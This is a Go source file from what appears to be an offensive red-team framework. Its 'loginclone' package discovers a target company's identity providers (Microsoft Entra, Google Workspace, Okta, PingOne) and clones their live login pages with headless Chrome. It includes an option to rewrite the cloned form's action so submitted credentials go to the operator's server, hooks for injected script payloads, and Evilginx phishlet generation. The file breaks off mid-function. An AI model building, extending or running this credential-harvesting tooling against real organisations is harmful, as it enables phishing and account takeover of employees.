// Package loginclone scrapes, clones and screenshots enterprise login pages —
// primarily the Microsoft Entra / Azure AD OAuth2 flow that every M365 tenant
// exposes at login.microsoftonline.com, but also Google Workspace, Okta and
// PingOne login endpoints discovered via OpenID Connect and DNS hinting.
//
// WHY A DEDICATED PACKAGE. The existing BITB builder (pkg/webweapon) produces
// the WINDOW (fake chrome, spoofed URL bar) and expects the operator to supply
// the page content. The lure designer's consumer/portal skins are style
// approximations, not live clones. This package closes the gap: given a company
// name or a tenant URL, it navigates to the real login page with a headless
// browser, waits for the JS-driven form to render, and emits a self-contained
// .html clone plus a PNG screenshot — ready for the BITB iframe, a credential
// harvester, or an awareness-training assessment.
//
// DESIGN PRINCIPLES (matching the rest of the codebase):
//
//   - Uses pkg/tunnel for headless Chrome (LaunchHeadless, CDPClient) — no new
//     browser dependency. Falls back to gowitness (pkg/witness) when only a
//     screenshot is needed.
//   - All output is in-memory or to an operator-supplied directory, never to a
//     well-known path (P4 Ephemeral by Default).
//   - The clone is a SNAPSHOT, not a proxy — it captures the rendered DOM at one
//     point in time and rewrites relative links. It does NOT relay credentials or
//     session tokens to Microsoft (that is Evilginx's job, documented as an
//     honest gap).
//   - Controller-only. NEVER imported by rascal/.
package loginclone

import (
	"bytes"
	"context"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"time"

	"internal/sync-mesh/pkg/logger"
	"internal/sync-mesh/pkg/tunnel"
)

// Options configures a login-page clone run.
type Options struct {
	// Company is the target organisation name used to discover the tenant login
	// URL. Ignored when TargetURL is set directly.
	Company string

	// Domain is the target organisation's email domain (e.g. "companyname.com").
	// Skips the company-name guessing and queries the domain directly.
	Domain string

	// TargetURL overrides automatic URL discovery and scrapes this URL directly.
	// Must be an https:// URL.
	TargetURL string

	// TenantID is an explicit Azure AD tenant GUID. When set, the URL is built
	// from it directly instead of running OpenID discovery.
	TenantID string

	// OutputDir receives the cloned .html and .png. Empty = temp dir (returned
	// in Result, cleaned up by the caller).
	OutputDir string

	// Timeout caps the overall operation. Default: 60s.
	Timeout time.Duration

	// SettleTime is how long to wait after navigation for the JS-driven login
	// form to finish rendering. Default: 3s.
	SettleTime time.Duration

	// FullPage captures a full-page screenshot instead of only the viewport.
	FullPage bool

	// InjectAction rewrites the cloned form's action URL to this value, so
	// submitted credentials are sent to the operator's server. Empty leaves
	// the form intact (harmless snapshot mode).
	InjectAction string

	// InjectScript is an optional <script> block appended to the cloned page.
	// Intended for hooking (e.g. browserhook's JS payload) or analytics.
	InjectScript string

	// SocksAddr routes the headless browser through a SOCKS5 proxy (e.g. the
	// mesh exit).
	SocksAddr string

	// ChromeBin overrides pkg/tunnel's FindChrome discovery.
	ChromeBin string

	// UserAgent overrides the default headless Chrome UA.
	UserAgent string
}

// Result holds the output of a clone run.
type Result struct {
	// TargetURL is the URL that was actually scraped (after discovery).
	TargetURL string `json:"target_url"`
	// FinalURL is where the browser ended up after redirects.
	FinalURL string `json:"final_url"`
	// PageTitle is the <title> of the rendered page.
	PageTitle string `json:"page_title"`

	// CloneHTML is the self-contained cloned page (all CSS inlined, images as
	// data URIs where captured, external scripts removed).
	CloneHTML []byte `json:"-"`
	// CloneB64 is the base64-encoded clone for API responses.
	CloneB64 string `json:"clone_b64,omitempty"`
	// ClonePath is the filesystem path when OutputDir was used.
	ClonePath string `json:"clone_path,omitempty"`

	// ScreenshotPNG is the rendered screenshot.
	ScreenshotPNG []byte `json:"-"`
	// ScreenshotB64 is the base64-encoded screenshot for API responses.
	ScreenshotB64 string `json:"screenshot_b64,omitempty"`
	// ScreenshotPath is the filesystem path when OutputDir was used.
	ScreenshotPath string `json:"screenshot_path,omitempty"`

	// FormFields lists the input fields found in the login form.
	FormFields []FormField `json:"form_fields,omitempty"`

	// Discovery holds how the target URL was resolved.
	Discovery string `json:"discovery,omitempty"`

	// TenantID is the Azure AD tenant GUID extracted from the discovery.
	TenantID string `json:"tenant_id,omitempty"`

	// IdPFindings lists ALL identity providers discovered for this domain, not
	// just the one used for the clone. A company often has Microsoft Entra AND
	// Okta AND Google Workspace — showing only the first hides the others.
	IdPFindings []IdPFinding `json:"idp_findings,omitempty"`

	// PhishletYAML is the generated Evilginx phishlet YAML for this target.
	PhishletYAML []byte `json:"-"`
	// PhishletB64 is the base64-encoded phishlet for API responses.
	PhishletB64 string `json:"phishlet_b64,omitempty"`

	// Errors that did not prevent the clone (e.g. failed image inlining).
	Warnings []string `json:"warnings,omitempty"`
}

// FormField is an input element found in the cloned login form.
type FormField struct {
	Name        string `json:"name"`
	Type        string `json:"type"`
	Placeholder string `json:"placeholder,omitempty"`
	ID          string `json:"id,omitempty"`
}

// IdPFinding represents one identity provider discovered for a domain.
type IdPFinding struct {
	Provider  string `json:"provider"`            // microsoft, google, okta, pingone, salesforce, adfs, generic
	Label     string `json:"label"`               // human-readable: "Azure AD Tenant", "Google Workspace", etc.
	TenantID  string `json:"tenant_id,omitempty"` // GUID or slug where applicable
	LoginURL  string `json:"login_url"`           // the discovered authorization endpoint
	Discovery string `json:"discovery"`           // how it was found
}

// RestGaps documents what this package does NOT do.
func RestGaps() []string {
	return []string{
		"The clone is a SNAPSHOT of the rendered DOM, not a live relay. It does not proxy credentials to the real IdP, so MFA flows and conditional-access policies are not exercised — pair with Evilginx or a custom reverse proxy for that.",
		"CSS @import, web fonts and background images loaded by JS after initial render may be missing from the clone. The page captures what the browser had at settle time.",
		"The discovery path (OpenID Connect .well-known) depends on the tenant having a public login endpoint. Private or B2C tenants may not answer.",
		"gowitness is used for screenshots when available; its GPL-3.0 license prevents vendoring.",
		"Headless Chrome is detectable (navigator.webdriver, missing plugins, etc.). The page may render differently or show a bot challenge.",
		"form action rewriting is NAIVE string replacement in the serialised DOM. A page that builds its POST target in JS will not be caught.",
		"Google Workspace discovery relies on MX records via dns.google; private MX configurations or split-horizon DNS will not be detected.",
		"Okta discovery only probes DOMAIN and SLUG.okta.com patterns; custom Okta domains (e.g. id.companyname.com) require TargetURL.",
		"PingOne discovery probes common auth.pingone.{com,eu,ca,asia} regions but requires the environment ID in the path; domain-only probing is best-effort.",
	}
}

// Techniques returns the MITRE ATT&CK techniques this capability maps to.
func Techniques() []string {
	return []string{
		"T1056.003", // Input Capture: Web Portal Capture
		"T1566.003", // Phishing: Spearphishing via Service
		"T1598.003", // Phishing for Information: Spearphishing Link
	}
}

// Clone scrapes and clones the target login page.
func Clone(ctx context.Context, o Options) (*Result, error) {
	if o.Timeout == 0 {
		o.Timeout = 60 * time.Second
	}
	if o.SettleTime == 0 {
		o.SettleTime = 3 * time.Second
	}

	ctx, cancel := context.WithTimeout(ctx, o.Timeout)
	defer cancel()

	res := &Result{}

	// ── Step 1: Resolve the target URL ──────────────────────────────────
	targetURL, discovery, err := resolveTarget(ctx, o)
	if err != nil {
		return nil, fmt.Errorf("target resolution: %w", err)
	}
	res.TargetURL = targetURL
	res.Discovery = discovery

	// Extract tenant ID from the discovered URL.
	res.TenantID = extractTenantID(targetURL)

	// ── Step 2: Launch headless browser ─────────────────────────────────
	chromePath := o.ChromeBin
	if chromePath == "" {
		chromePath, err = tunnel.FindChrome()
		if err != nil {
			return nil, fmt.Errorf("Chrome not found (set ChromeBin or install Chrome): %w", err)
		}
	}

	extraArgs := []string{}
	if o.SocksAddr != "" {
		extraArgs = append(extraArgs, "--proxy-server=socks5://"+o.SocksAddr)
	}
	if o.UserAgent != "" {
		extraArgs = append(extraArgs, "--user-agent="+o.UserAgent)
	}

	debugPort, proc, profileDir, err := tunnel.LaunchHeadlessWithBrowser(chromePath, "rd-loginclone", extraArgs...)
	if err != nil {
		return nil, fmt.Errorf("launch headless Chrome: %w", err)
	}
	defer func() {
		proc.Kill()
		proc.Wait()
		os.RemoveAll(profileDir)
	}()

	cdp := tunnel.NewCDPClient(debugPort)
	if err := cdp.Connect(ctx); err != nil {
		return nil, fmt.Errorf("CDP connect: %w", err)
	}
	defer cdp.Close()

	// ── Step 3: Navigate to login page ──────────────────────────────────
	logger.Info("loginclone: navigating to %s", targetURL)
	if err := cdp.NavigateTo(ctx, targetURL); err != nil {
		return nil, fmt.Errorf("navigate to %s: %w", targetURL, err)
	}

	// Wait for the page to settle (Microsoft login is heavily JS-driven).
	select {
	case <-time.After(o.SettleTime):
	case <-ctx.Done():
		return nil, ctx.Err()
	}

	// ── Step 4: Extract rendered page info ──────────────────────────────
	finalURL, _ := cdp.Execute(ctx, "window.location.href")
	res.FinalURL = strings.Trim(finalURL, `"`)

	title, _ := cdp.Execute(ctx, "document.title")
	res.PageTitle = strings.Trim(title, `"`)

	// ── Step 5: Extract form fields ─────────────────────────────────────
	fieldsJSON, err := cdp.Execute(ctx, extractFieldsJS)
	if err == nil && fieldsJSON != "" {
		var fields []FormField
		if json.Unmarshal([]byte(fieldsJSON), &fields) == nil {
			res.FormFields = fields
		}
	}

	// ── Step 6: Clone the DOM ───────────────────────────────────────────
	cloneHTML, err := clonePage(ctx, cdp, o, res)
	if err != nil {
		res.Warnings = append(res.Warnings, "DOM clone: "+err.Error())
	} else {
		res.CloneHTML = cloneHTML
		res.CloneB64 = base64.StdEncoding.EncodeToString(cloneHTML)
	}

	// ── Step 7: Screenshot ──────────────────────────────────────────────
	screenshot, shotWarn, err := captureScreenshot(ctx, cdp, o.FullPage)
	if shotWarn != "" {
		res.Warnings = append(res.Warnings, "screenshot: "+shotWarn)
	}
	if err != nil {
		res.Warnings = append(res.Warnings, "screenshot: "+err.Error())
	} else {
		res.ScreenshotPNG = screenshot
		res.ScreenshotB64 = base64.StdEncoding.EncodeToString(screenshot)
	}

	// ── Step 8: Write to disk if requested ──────────────────────────────
	if err := writeOutput(o, res); err != nil {
		res.Warnings = append(res.Warnings, "write output: "+err.Error())
	}

	// ── Step 9: Generate Evilginx phishlet ──────────────────────────────
	phishlet, err := GeneratePhishlet(res)
	if err != nil {
		res.Warnings = append(res.Warnings, "phishlet: "+err.Error())
	} else {
		res.PhishletYAML = phishlet
		res.PhishletB64 = base64.StdEncoding.EncodeToString(phishlet)
	}

	// ── Step 10: Discover ALL IdPs for the domain ───────────────────────
	// The primary discovery (Step 1) picks ONE strategy for the clone. This
	// step probes all known IdPs so the UI can list every finding.
	domain := o.Domain
	if domain == "" && o.Company != "" && strings.Contains(o.Company, ".") {
		domain = o.Company
	}
	if domain != "" {
		res.IdPFindings = discoverAllIdPs(ctx, domain)
	}

	return res, nil
}

// ── Target resolution ───────────────────────────────────────────────────────

// resolveTarget determines the login URL from the options. It is deliberately
// SMART about what the operator typed: a full URL is used directly (with the
// tenant GUID extracted from the path), a domain-shaped string triggers OpenID
// discovery, a UUID triggers a tenant-ID build, and anything else is treated as
// a company name for the guessing path. The user should never have to think
// about which field to fill — one input is enough.
func resolveTarget(ctx context.Context, o Options) (targetURL, discovery string, err error) {
	// Direct URL wins — and if it's a microsoftonline URL we still use it
	// directly (the tenant GUID is extracted later from the result).
	if o.TargetURL != "" {
		u, err := url.Parse(o.TargetURL)
		if err != nil || u.Scheme == "" {
			return "", "", fmt.Errorf("invalid target URL: %s", o.TargetURL)
		}
		tid := extractTenantID(o.TargetURL)
		disc := "direct URL"
		if tid != "" && tid != "unknown" && tid != "common" {
			disc = fmt.Sprintf("direct URL (tenant: %s)", tid)
		}
		return o.TargetURL, disc, nil
	}

	// Explicit tenant ID.
	if o.TenantID != "" {
		u := fmt.Sprintf(
			"https://login.microsoftonline.com/%s/oauth2/v2.0/authorize?client_id=00000003-0000-0ff1-ce00-000000000000&response_type=code&scope=openid+profile+email&redirect_uri=https://login.microsoftonline.com/common/oauth2/nativeclient",
			url.PathEscape(o.TenantID),
		)
		return u, fmt.Sprintf("explicit tenant ID (%s)", o.TenantID), nil
	}

	// Direct domain takes precedence over company-name guessing.
	if o.Domain != "" {
		return discoverByDomain(ctx, o.Domain)
	}

	// Company name → discover tenant.
	if o.Company == "" {
		return "", "", errors.New("one of Company, Domain, TargetURL or TenantID is required")
	}

	// SMART: if the company field looks like a URL, treat it as one.
	if strings.HasPrefix(o.Company, "https://") || strings.HasPrefix(o.Company, "http://") {
		o.TargetURL = o.Company
		return resolveTarget(ctx, o)
	}

	// SMART: if the company field looks like a domain (contains a dot), treat it
	// as a domain for direct discovery.
	if strings.Contains(o.Company, ".") && !strings.Contains(o.Company, " ") {
		return discoverByDomain(ctx, o.Company)
	}

	// SMART: if the company field looks like a UUID, treat it as a tenant ID.
	if isUUIDString(o.Company) {
		o.TenantID = o.Company
		return resolveTarget(ctx, o)
	}

	return discoverByCompany(ctx, o.Company)
}

// discoverAllIdPs probes ALL known IdP strategies for a domain and returns
// every finding. This runs AFTER the primary discovery (which picks the best
// candidate for the actual clone) and populates Result.IdPFindings so the UI
// can show all discovered providers — not just the one that was cloned.
func discoverAllIdPs(ctx context.Context, domain string) []IdPFinding {
	if domain == "" {
		return nil
	}
	domain = strings.ToLower(strings.TrimSpace(domain))
	client := &http.Client{Timeout: 8 * time.Second}
	var findings []IdPFinding

	// Microsoft Entra.
	wellKnown := fmt.Sprintf("https://login.microsoftonline.com/%s/.well-known/openid-configuration", domain)
	if req, err := http.NewRequestWithContext(ctx, http.MethodGet, wellKnown, nil); err == nil {
		if resp, err := client.Do(req); err == nil {
			body, _ := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
			resp.Body.Close()
			if resp.StatusCode == 200 {
				var oidc struct {
					AuthorizationEndpoint string `json:"authorization_endpoint"`
					Issuer                string `json:"issuer"`
				}
				if json.Unmarshal(body, &oidc) == nil && oidc.AuthorizationEndpoint != "" {
					tid := extractTenantID(oidc.Issuer)
					authURL := oidc.AuthorizationEndpoint + "?client_id=00000003-0000-0ff1-ce00-000000000000&response_type=code&scope=openid+profile+email&redirect_uri=" + url.QueryEscape("https://login.microsoftonline.com/common/oauth2/nativeclient")
					findings = append(findings, IdPFinding{
						Provider: "microsoft", Label: "Azure AD / Entra ID",
						TenantID: tid, LoginURL: authURL,
						Discovery: fmt.Sprintf("OpenID Connect on login.microsoftonline.com/%s", domain),
					})
				}
			}
		}
	}

	// Google Workspace (MX check).
	if u, disc, err := discoverGoogleWorkspace(ctx, client, domain); err == nil {
		findings = append(findings, IdPFinding{
			Provider: "google", Label: "Google Workspace",
			LoginURL: u, Discovery: disc,
		})
	}

	// Okta.
	if u, disc, err := discoverOkta(ctx, client, domain); err == nil {
		slug := strings.Split(domain, ".")[0]
		findings = append(findings, IdPFinding{
			Provider: "okta", Label: "Okta",
			TenantID: slug, LoginURL: u, Discovery: disc,
		})
	}

	// PingOne.
	if u, disc, err := discoverPingOne(ctx, client, domain); err == nil {
		findings = append(findings, IdPFinding{
			Provider: "pingone", Label: "PingOne",
			LoginURL: u, Discovery: disc,
		})
	}

	// Salesforce (direct pattern).
	if domain == "salesforce.com" || strings.HasSuffix(domain, ".salesforce.com") ||
		domain == "force.com" || strings.HasSuffix(domain, ".force.com") {
		findings = append(findings, IdPFinding{
			Provider: "salesforce", Label: "Salesforce",
			LoginURL:  "https://login.salesforce.com/",
			Discovery: "Salesforce domain pattern",
		})
	}

	return findings
}

// idpHintFromDomain returns a hint for which IdP to try FIRST based on well-known
// domain patterns. An empty string means "use the default Microsoft-first cascade".
func idpHintFromDomain(domain string) string {
	// Exact matches or suffixes for known IdPs.
	switch {
	case domain == "google.com" || strings.HasSuffix(domain, ".google.com") ||
		domain == "gmail.com" || strings.HasSuffix(domain, ".gmail.com"):
		return "google"
	case domain == "okta.com" || strings.HasSuffix(domain, ".okta.com") ||
		domain == "oktapreview.com" || strings.HasSuffix(domain, ".oktapreview.com"):
		return "okta"
	case domain == "pingone.com" || strings.HasSuffix(domain, ".pingone.com") ||
		domain == "pingidentity.com" || strings.HasSuffix(domain, ".pingidentity.com"):
		return "pingone"
	case domain == "salesforce.com" || strings.HasSuffix(domain, ".salesforce.com") ||
		domain == "force.com" || strings.HasSuffix(domain, ".force.com"):
		return "salesforce"
	}
	return ""
}

func isUUIDString(s string) bool {
	if len(s) != 36 {
		return false
	}
	for i, c := range s {
		if i == 8 || i == 13 || i == 18 || i == 23 {
			if c != '-' {
				return false
			}
		} else if !((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F')) {
			return false
		}
	}
	return true
}

// discoverByDomain queries a specific domain directly (no guessing).
func discoverByDomain(ctx context.Context, domain string) (string, string, error) {
	domain = strings.ToLower(strings.TrimSpace(domain))
	if domain == "" {
		return "", "", errors.New("empty domain")
	}

	client := &http.Client{Timeout: 10 * time.Second}

	// IdP-HINT: if the domain obviously belongs to a non-Microsoft IdP, try
	// that IdP FIRST. Almost every company has an Entra tenant (even Okta and
	// Salesforce themselves), so the Microsoft OIDC strategy would always
	// "succeed" and hide the real IdP. The hint reverses the order for known
	// domains so the operator gets the login page they expect.
	hint := idpHintFromDomain(domain)

	switch hint {
	case "google":
		if u, d, err := discoverGoogleWorkspace(ctx, client, domain); err == nil {
			return u, d, nil
		}
	case "okta":
		if u, d, err := discoverOkta(ctx, client, domain); err == nil {
			return u, d, nil
		}
	case "pingone":
		if u, d, err := discoverPingOne(ctx, client, domain); err == nil {
			return u, d, nil
		}
	case "salesforce":
		// Salesforce has its own login at login.salesforce.com.
		authURL := "https://login.salesforce.com/services/oauth2/authorize?response_type=code&client_id=3MVG9A2kN3Bn17hv&redirect_uri=https://login.salesforce.com&scope=openid"
		return authURL, fmt.Sprintf("Salesforce login for %s", domain), nil
	}

	// Strategy 1: Microsoft OpenID Connect discovery.
	wellKnown := fmt.Sprintf("https://login.microsoftonline.com/%s/.well-known/openid-configuration", domain)
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, wellKnown, nil)
	if err == nil {
		resp, err := client.Do(req)
		if err == nil {
			body, _ := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
			resp.Body.Close()
			if resp.StatusCode == 200 {
				var oidc struct {
					AuthorizationEndpoint string `json:"authorization_endpoint"`
					Issuer                string `json:"issuer"`
				}
				if json.Unmarshal(body, &oidc) == nil && oidc.AuthorizationEndpoint != "" {
					authURL := oidc.AuthorizationEndpoint +
						"?client_id=00000003-0000-0ff1-ce00-000000000000" +
						"&response_type=code" +
						"&scope=openid+profile+email" +
						"&redirect_uri=" + url.QueryEscape("https://login.microsoftonline.com/common/oauth2/nativeclient")
					tenantID := extractTenantID(oidc.Issuer)
					disc := fmt.Sprintf("OpenID discovery on %s (tenant: %s)", domain, tenantID)
					return authURL, disc, nil
				}
			}
		}
	}

	// Strategy 2: GetUserRealm.
	realmURL := fmt.Sprintf("https://login.microsoftonline.com/getuserrealm.srf?login=user@%s&json=1", domain)
	req, err = http.NewRequestWithContext(ctx, http.MethodGet, realmURL, nil)
	if err == nil {
		resp, err := client.Do(req)
		if err == nil {
			body, _ := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
			resp.Body.Close()
			if resp.StatusCode == 200 {
				var realm struct {
					NameSpaceType       string `json:"NameSpaceType"`
					DomainName          string `json:"DomainName"`
					AuthURL             string `json:"AuthURL"`
					FederationBrandName string `json:"FederationBrandName"`
				}
				if json.Unmarshal(body, &realm) == nil {
					if realm.NameSpaceType == "Federated" && realm.AuthURL != "" {
						disc := fmt.Sprintf("UserRealm federated on %s (brand: %s)", domain, realm.FederationBrandName)
						return realm.AuthURL, disc, nil
					}
					if realm.NameSpaceType == "Managed" {
						authURL := fmt.Sprintf(
							"https://login.microsoftonline.com/%s/oauth2/v2.0/authorize?client_id=00000003-0000-0ff1-ce00-000000000000&response_type=code&scope=openid+profile+email&redirect_uri=%s",
							url.PathEscape(domain),
							url.QueryEscape("https://login.microsoftonline.com/common/oauth2/nativeclient"),
						)
						disc := fmt.Sprintf("UserRealm managed on %s", domain)
						return authURL, disc, nil
					}
				}
			}
		}
	}

	// Strategy 3: Google Workspace — check MX records for Google, then build
	// a Google OAuth2 login URL with the hd (hosted domain) hint.
	if u, disc, err := discoverGoogleWorkspace(ctx, client, domain); err == nil {
		return u, disc, nil
	}

	// Strategy 4: Okta — try the domain itself as an Okta org, then the
	// common SLUG.okta.com pattern.
	if u, disc, err := discoverOkta(ctx, client, domain); err == nil {
		return u, disc, nil
	}

	// Strategy 5: PingOne — try auth.pingone.com with the domain.
	if u, disc, err := discoverPingOne(ctx, client, domain); err == nil {
		return u, disc, nil
	}

	return "", "", fmt.Errorf("could not discover a login endpoint for domain %q", domain)
}

// discoverByCompany tries multiple strategies to find the login URL for a
// company name.
func discoverByCompany(ctx context.Context, company string) (string, string, error) {
	// Normalise: lowercase, trim, strip common suffixes for the domain guess.
	slug := strings.ToLower(strings.TrimSpace(company))
	slug = strings.NewReplacer(" ", "", ",", "", ".", "", "&", "", "gmbh", "", "inc", "", "ltd", "", "ag", "", "corp", "").Replace(slug)

	// Strategy 1: OpenID Connect discovery on the guessed domain.
	// Microsoft tenants expose .well-known/openid-configuration at
	// login.microsoftonline.com/<domain>.
	guesses := []string{
		slug + ".com",
		slug + ".de",
		slug + ".onmicrosoft.com",
		slug + ".io",
		slug + ".net",
		slug + ".org",
	}

	client := &http.Client{Timeout: 10 * time.Second}

	for _, domain := range guesses {
		wellKnown := fmt.Sprintf("https://login.microsoftonline.com/%s/.well-known/openid-configuration", domain)
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, wellKnown, nil)
		if err != nil {
			continue
		}
		resp, err := client.Do(req)
		if err != nil {
			continue
		}
		body, _ := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
		resp.Body.Close()

		if resp.StatusCode != 200 {
			continue
		}

		var oidc struct {
			AuthorizationEndpoint string `json:"authorization_endpoint"`
			Issuer                string `json:"issuer"`
		}
		if json.Unmarshal(body, &oidc) != nil || oidc.AuthorizationEndpoint == "" {
			continue
		}

		// Build the actual login URL from the discovered endpoint.
		authURL := oidc.AuthorizationEndpoint +
			"?client_id=00000003-0000-0ff1-ce00-000000000000" +
			"&response_type=code" +
			"&scope=openid+profile+email" +
			"&redirect_uri=" + url.QueryEscape("https://login.microsoftonline.com/common/oauth2/nativeclient")

		tenantID := extractTenantID(oidc.Issuer)
		disc := fmt.Sprintf("OpenID discovery on %s (tenant: %s)", domain, tenantID)
		return authURL, disc, nil
	}

	// Strategy 2: Try the GetUserRealm endpoint which accepts any email-
	// shaped string and reveals whether the domain is managed/federated.
	for _, domain := range guesses {
		realmURL := fmt.Sprintf(
			"https://login.microsoftonline.com/getuserrealm.srf?login=user@%s&json=1",
			domain,
		)
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, realmURL, nil)
		if err != nil {
			continue
		}
		resp, err := client.Do(req)
		if err != nil {
			continue
		}
		body, _ := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
		resp.Body.Close()

		if resp.StatusCode != 200 {
			continue
		}

		var realm struct {
			NameSpaceType       string `json:"NameSpaceType"`
			DomainName          string `json:"DomainName"`
			AuthURL             string `json:"AuthURL"`
			FederationBrandName string `json:"FederationBrandName"`
		}
		if json.Unmarshal(body, &realm) != nil {
			continue
		}
		if realm.NameSpaceType != "Managed" && realm.NameSpaceType != "Federated" {
			continue
		}

		// For federated domains, use the provided AuthURL.
		if realm.NameSpaceType == "Federated" && realm.AuthURL != "" {
			disc := fmt.Sprintf("UserRealm federated on %s (brand: %s)", domain, realm.FederationBrandName)
			return realm.AuthURL, disc, nil
		}

		// Managed domain — build a standard OAuth2 URL.
		authURL := fmt.Sprintf(
			"https://login.microsoftonline.com/%s/oauth2/v2.0/authorize?client_id=00000003-0000-0ff1-ce00-000000000000&response_type=code&scope=openid+profile+email&redirect_uri=%s",
			url.PathEscape(domain),
			url.QueryEscape("https://login.microsoftonline.com/common/oauth2/nativeclient"),
		)
		disc := fmt.Sprintf("UserRealm managed on %s", domain)
		return authURL, disc, nil
	}

	// Strategy 3: Try GetCredentialType which reveals tenant existence.
	for _, domain := range guesses {
		credTypeURL := "https://login.microsoftonline.com/common/GetCredentialType"
		payload := fmt.Sprintf(`{"username":"user@%s","isOtherIdpSupported":true,"checkPhones":false,"isRemoteNGCSupported":true,"isCookieBannerShown":false,"isFidoSupported":false,"forceotclogin":false}`, domain)
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, credTypeURL, bytes.NewBufferString(payload))
		if err != nil {
			continue
		}
		req.Header.Set("Content-Type", "application/json")
		resp, err := client.Do(req)
		if err != nil {
			continue
		}
		body, _ := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
		resp.Body.Close()

		if resp.StatusCode != 200 {
			continue
		}

		var credType struct {
			IfExistsResult int `json:"IfExistsResult"`
			ThrottleStatus int `json:"ThrottleStatus"`
			DomainType     int `json:"DomainType"`
			EstsProperties struct {
				UserTenantBranding interface{} `json:"UserTenantBranding"`
			} `json:"EstsProperties"`
		}
		if json.Unmarshal(body, &credType) != nil {
			continue
		}
		// DomainType 3 = managed, 4 = federated, 2 = unknown/consumer
		if credType.DomainType < 3 {
			continue
		}

		authURL := fmt.Sprintf(
			"https://login.microsoftonline.com/%s/oauth2/v2.0/authorize?client_id=00000003-0000-0ff1-ce00-000000000000&response_type=code&scope=openid+profile+email&redirect_uri=%s",
			url.PathEscape(domain),
			url.QueryEscape("https://login.microsoftonline.com/common/oauth2/nativeclient"),
		)
		disc := fmt.Sprintf("GetCredentialType on %s (domainType: %d)", domain, credType.DomainType)
		return authURL, disc, nil
	}

	// Strategy 4: Google Workspace — check guessed domains for Google MX.
	for _, domain := range guesses {
		if u, disc, err := discoverGoogleWorkspace(ctx, client, domain); err == nil {
			return u, disc, nil
		}
	}

	// Strategy 5: Okta — try SLUG.okta.com directly (no domain TLD needed).
	if u, disc, err := discoverOkta(ctx, client, slug+".okta.com"); err == nil {
		return u, disc, nil
	}

	// Strategy 6: PingOne — try auth.pingone.com with guessed domains.
	for _, domain := range guesses {
		if u, disc, err := discoverPingOne(ctx, client, domain); err == nil {
			return u, disc, nil
		}
	}

	return "", "", fmt.Errorf("could not discover a login endpoint for %q — try setting TargetURL directly", company)
}

var tenantIDRe = regexp.MustCompile(`/([0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12})/`)

func extractTenantID(issuer string) string {
	m := tenantIDRe.FindStringSubmatch(issuer)
	if len(m) > 1 {
		return m[1]
	}
	// Fall back to the path segment after the host.
	if u, err := url.Parse(issuer); err == nil {
		parts := strings.Split(strings.Trim(u.Path, "/"), "/")
		if len(parts) > 0 {
			return parts[0]
		}
	}
	return "unknown"
}

// ── Multi-IdP discovery helpers ─────────────────────────────────────────────

// googleOIDCEndpoint is the static Google OpenID Connect discovery endpoint.
// Unlike Microsoft, Google uses a single well-known URL for all tenants; the
// hosted-domain hint (hd=) tells the login page which Workspace domain to
// brand.
const googleOIDCEndpoint = "https://accounts.google.com/.well-known/openid-configuration"

// googlePreviewClientID is a generic Google OAuth2 client ID used only to
// render the branded login page preview. It is NOT a secret — it is the public
// client ID for "Google Sign-In" that any page can use. The important part is
// the hd= domain hint that triggers the Workspace-branded login.
const googlePreviewClientID = "764086051850-6qr4p6gpi6hn506pt8ejuq83di341hur.apps.googleusercontent.com"

// discoverGoogleWorkspace checks whether a domain is a Google Workspace domain
// by querying its MX records via the public DNS-over-HTTPS resolver and verifying
// that the Google OIDC endpoint is reachable. Returns a branded Google OAuth2
// login URL with the hd= domain hint.
func discoverGoogleWorkspace(ctx context.Context, client *http.Client, domain string) (string, string, error) {
	// Step 1: Check MX records for Google via DNS-over-HTTPS.
	mxURL := fmt.Sprintf("https://dns.google/resolve?name=%s&type=MX", url.QueryEscape(domain))
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, mxURL, nil)
	if err != nil {
		return "", "", err
	}
	resp, err := client.Do(req)
	if err != nil {
		return "", "", fmt.Errorf("DNS MX lookup for %s: %w", domain, err)
	}
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
	resp.Body.Close()

	if resp.StatusCode != 200 {
		return "", "", fmt.Errorf("DNS MX lookup for %s returned %d", domain, resp.StatusCode)
	}

	// The dns.google JSON response has Answer[].data containing the MX record.
	var dnsResp struct {
		Answer []struct {
			Data string `json:"data"`
		} `json:"Answer"`
	}
	if json.Unmarshal(body, &dnsResp) != nil {
		return "", "", fmt.Errorf("DNS MX parse for %s failed", domain)
	}

	hasGoogle := false
	for _, a := range dnsResp.Answer {
		if strings.Contains(strings.ToLower(a.Data), "google") ||
			strings.Contains(strings.ToLower(a.Data), "googlemail") {
			hasGoogle = true
			break
		}
	}
	if !hasGoogle {
		return "", "", fmt.Errorf("domain %s does not have Google MX records", domain)
	}

	// Step 2: Verify the Google OIDC endpoint is reachable (static, always up,
	// but validates our HTTP client path).
	req, err = http.NewRequestWithContext(ctx, http.MethodGet, googleOIDCEndpoint, nil)
	if err != nil {
		return "", "", err
	}
	resp, err = client.Do(req)
	if err != nil {
		return "", "", fmt.Errorf("Google OIDC discovery: %w", err)
	}
	resp.Body.Close()
	if resp.StatusCode != 200 {
		return "", "", fmt.Errorf("Google OIDC discovery returned %d", resp.StatusCode)
	}

	// Step 3: Build the branded login URL with the hosted-domain hint.
	authURL := "https://accounts.google.com/o/oauth2/v2/auth" +
		"?client_id=" + googlePreviewClientID +
		"&response_type=code" +
		"&scope=openid+email+profile" +
		"&redirect_uri=" + url.QueryEscape("https://accounts.google.com/o/oauth2/approval") +
		"&hd=" + url.QueryEscape(domain)

	disc := fmt.Sprintf("Google Workspace MX discovery on %s", domain)
	return authURL, disc, nil
}

// discoverOkta tries to find an Okta OpenID Connect endpoint for the domain.
// It checks two patterns: the domain itself (self-hosted Okta at DOMAIN) and
// the SLUG.okta.com pattern derived from the domain prefix.
func discoverOkta(ctx context.Context, client *http.Client, domain string) (string, string, error) {
